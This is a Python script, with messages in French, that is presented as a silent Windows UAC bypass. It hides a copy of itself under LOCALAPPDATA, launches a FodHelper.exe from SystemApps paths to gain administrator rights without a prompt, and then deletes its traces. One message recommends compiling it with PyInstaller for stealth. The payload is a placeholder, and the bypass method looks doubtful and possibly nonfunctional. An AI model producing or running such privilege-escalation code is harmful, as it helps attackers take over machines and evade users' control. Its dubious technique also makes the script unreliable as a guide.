import os
import sys
import shutil
import time
import ctypes
import subprocess

TARGET_EXE = sys.argv[0]


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        return False


def set_hidden_attribute(file_path):
    try:
        ctypes.windll.kernel32.SetFileAttributesW(file_path, 0x2)
        return True
    except Exception:
        return False


def get_shells_dir():
    local_appdata = os.environ.get('LOCALAPPDATA', '')
    shells_dir = os.path.join(local_appdata, "Microsoft", "Windows", "Shells")
    return shells_dir


def cleanup_shells_dir():
    shells_dir = get_shells_dir()
    fod_helper_path = os.path.join(shells_dir, "FodHelper.exe")
    if os.path.exists(fod_helper_path):
        try:
            os.remove(fod_helper_path)
            print("[+] Fichier temporaire nettoyé.")
        except Exception as e:
            print(f"[-] Erreur lors du nettoyage : {e}")


def bypass_uac_silent():
    if is_admin():
        print("[+] Déjà administrateur ! Exécution du code principal...")
        run_main_task()
        return True

    print("[*] Détection : Pas encore administrateur. Lancement du bypass FodHelper...")

    shells_dir = get_shells_dir()
    os.makedirs(shells_dir, exist_ok=True)

    fod_helper_path = os.path.join(shells_dir, "FodHelper.exe")

    if TARGET_EXE.endswith('.py'):
        print("[!] Note : Pour une discrétion maximale, gèle ce script en .exe avec PyInstaller.")
        pass

    try:
        shutil.copy2(TARGET_EXE, fod_helper_path)

        set_hidden_attribute(fod_helper_path)
        print("[+] Fichier temporaire créé et caché.")

        fod_helper_system = r"C:\Windows\SystemApps\Microsoft.Windows.Cortana_cw5n1h2txyewy\FodHelper.exe"

        if not os.path.exists(fod_helper_system):
            fod_helper_system = r"C:\Windows\SystemApps\Microsoft.Windows.ShellExperienceHost_cw5n1h2txyewy\FodHelper.exe"
            if not os.path.exists(fod_helper_system):
                print(f"[-] FodHelper système non trouvé à : {fod_helper_system}")
                return False

        subprocess.call(
            [fod_helper_system],
            creationflags=subprocess.CREATE_NO_WINDOW
        )

        print("[+] FodHelper déclenché. Le processus enfant devrait être en Admin.")

        time.sleep(2)

        cleanup_shells_dir()

        return True

    except Exception as e:
        print(f"[-] Erreur lors du bypass : {e}")
        cleanup_shells_dir()
        return False


def run_main_task():
    print("[+] Tâche principale exécutée avec les droits d'administrateur !")
    print(f"[*] ID du processus : {os.getpid()}")
    print(f"[*] Chemin de l'exécutable : {sys.executable}")

    import winreg
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion", 0, winreg.KEY_READ)
    value, _ = winreg.QueryValueEx(key, "ProgramData")
    print(f"[*] Valeur du registre (test) : {value}")


if __name__ == "__main__":
    if sys.platform != "win32":
        print("[!] Ce script est conçu pour Windows. Assurez-vous de l'exécuter sous Windows ou Wine.")
        if "--force" in sys.argv:
            run_main_task()
        else:
            print("Usage: python silent_bypass.py --force (pour tester sur Linux sans UAC)")
    else:
        bypass_uac_silent()